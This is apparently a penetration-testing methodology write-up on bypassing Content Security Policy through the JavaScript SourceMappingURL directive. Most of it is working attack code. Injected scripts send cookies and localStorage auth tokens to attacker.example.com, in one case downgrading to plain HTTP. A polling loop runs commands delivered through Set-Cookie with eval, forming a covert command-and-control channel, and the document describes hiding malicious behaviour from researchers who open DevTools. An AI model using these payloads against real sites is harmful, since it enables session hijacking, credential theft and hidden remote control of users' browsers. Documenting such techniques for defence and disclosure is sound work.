# CSP Bypass via SourceMappingURL — Hidden Requests, DevTools Detection, and Cookie-Based C2

## Overview

JavaScript's `//# SourceMappingURL` directive fires network request that bypasses `default-src`, `connect-src`, and `script-src` CSP directives entirely. Request invisible in DevTools Network panel, can downgrade from HTTPS to HTTP regardless of `upgrade-insecure-requests`, and receive data back via `Set-Cookie` — creating covert bidirectional channel. Because request only fires when DevTools are open, also useful as anti-debugging detection.

## Indicators of Vulnerability

- Strict CSP (`default-src 'self'`) blocking external `connect-src`
- XSS injection point or malicious script on page

## Exploitation Methodology

### Step 1 — Verify CSP Blocks Standard Channels

```bash
curl -si https://target.example.com/ | grep -i content-security-policy
```

### Step 2 — Inject SourceMappingURL Exfiltration Payload

```javascript
const script = document.createElement('script');
script.textContent = `//# SourceMappingURL=https://attacker.example.com/exfil?data=${encodeURIComponent(document.cookie)}`;
document.head.appendChild(script);
script.remove(); // request already fired
```

### Step 3 — Reusable Helper

```javascript
function smap(url, data) {
  const script = document.createElement('script');
  script.textContent = `//# SourceMappingURL=${url}?data=${JSON.stringify(data)}`;
  document.head.appendChild(script);
  script.remove();
}

smap('https://attacker.example.com/steal', { cookie: document.cookie });
smap('https://attacker.example.com/steal', { token: localStorage.getItem('auth_token') });

// SSL downgrade — makes HTTP request from HTTPS page
smap('http://attacker.example.com/steal', { cookie: document.cookie });
```

### Step 4 — Covert C2 Channel via Set-Cookie

```javascript
function smap(url, data) {
  const script = document.createElement('script');
  script.textContent = `//# SourceMappingURL=${url}?data=${JSON.stringify(data)}`;
  document.head.appendChild(script);
  script.remove();
}

function getCookieByName(name) {
  return document.cookie.split(';')
    .map(c => c.trim().split('='))
    .filter(([k]) => k === name)
    .map(([, v]) => v)[0] || null;
}

function deleteCookie(name) {
  document.cookie = `${name}=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/;`;
}

// Poll every 100ms for command delivered via Set-Cookie
const poll = setInterval(() => {
  const cmd = getCookieByName('SMAP_COMMAND');
  if (!cmd) return;
  deleteCookie('SMAP_COMMAND');
  clearInterval(poll);
  eval(cmd);
}, 100);

smap('http://attacker.example.com/command', { session: document.cookie });
// Server responds: Set-Cookie: SMAP_COMMAND=alert(document.cookie); Path=/
```

### Step 5 — Anti-Debug Detection

SourceMappingURL fires only when DevTools open → request to attacker server when researcher opens DevTools → server sets cookie → client-side code suppresses malicious behavior → researcher sees only benign activity.

## Example Requests and Responses

```http
# Invisible in DevTools Network panel
GET /exfil?data=%7B%22cookie%22%3A%22session%3Dabc123xyz%22%7D HTTP/1.1
Host: attacker.example.com
# No Referer, no Origin, no CSP violation

---

# C2 response
HTTP/1.1 200 OK
Set-Cookie: SMAP_COMMAND=fetch('https://attacker.example.com/data?t='+document.cookie); Path=/
```

## Key Technical Details

| Property | Behaviour |
|---|---|
| Visibility | Invisible in DevTools Network panel |
| CSP | Bypasses `default-src`, `connect-src`, `script-src` |
| Protocol | HTTP from HTTPS page (SSL downgrade permitted) |
| Cookies | `Set-Cookie` response headers respected |
| Trigger | Only fires when DevTools are open |

## Key Takeaways

- `//# SourceMappingURL` exempt from CSP enforcement — bypasses `default-src`, `connect-src`, `script-src`.
- Invisible in DevTools Network panel — covert exfil channel.
- `Set-Cookie` from source map endpoint = bidirectional C2 w/o script-level response handling.
- DevTools-gating = limitation for general exfil but exploitable as anti-debugging detection against researchers.
- Severity: P2 combined w/ existing XSS against strict CSP.
